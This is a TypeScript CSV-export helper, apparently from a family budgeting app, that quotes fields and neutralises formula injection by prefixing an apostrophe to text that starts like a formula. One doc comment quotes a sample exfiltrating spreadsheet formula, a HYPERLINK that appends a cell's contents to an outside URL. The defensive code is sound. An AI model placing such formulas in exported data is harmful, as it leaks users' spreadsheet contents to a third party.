export const CSV_BOM = '﻿'

export type CsvCell = string | number | null | undefined

/** RFC-4180 field: quoted whenever it contains the delimiter, a quote, or a line break; inner quotes doubled. */
export function csvField(value: CsvCell, delimiter: string): string {
  const s = value == null ? '' : String(value)
  if (s.includes(delimiter) || s.includes('"') || s.includes('\n') || s.includes('\r')) {
    return `"${s.replace(/"/g, '""')}"`
  }
  return s
}

// What a spreadsheet takes for the start of a formula: = + - @, and a tab or
// carriage return in front of one.
const FORMULA_START = /^[=+\-@\t\r]/

/**
 * Free text a user (or another family member: categories are shared) typed —
 * a name, a note, a tag — made safe to open in Excel or Sheets: one that
 * starts like a formula (`=HYPERLINK("https://…?d="&A2;"Їжа")`) gets a
 * leading apostrophe, so it's shown as text instead of being run. Only for
 * text columns: amounts like "-81,60" start with "-" and must stay numbers.
 */
export function safeText(value: string | null | undefined): string {
  if (!value) return ''
  return FORMULA_START.test(value) ? `'${value}` : value
}

/** Joins rows with CRLF, fields with `delimiter`. Does not prepend a BOM. */
export function toCsv(rows: CsvCell[][], delimiter: string): string {
  return rows.map((row) => row.map((cell) => csvField(cell, delimiter)).join(delimiter)).join('\r\n')
}
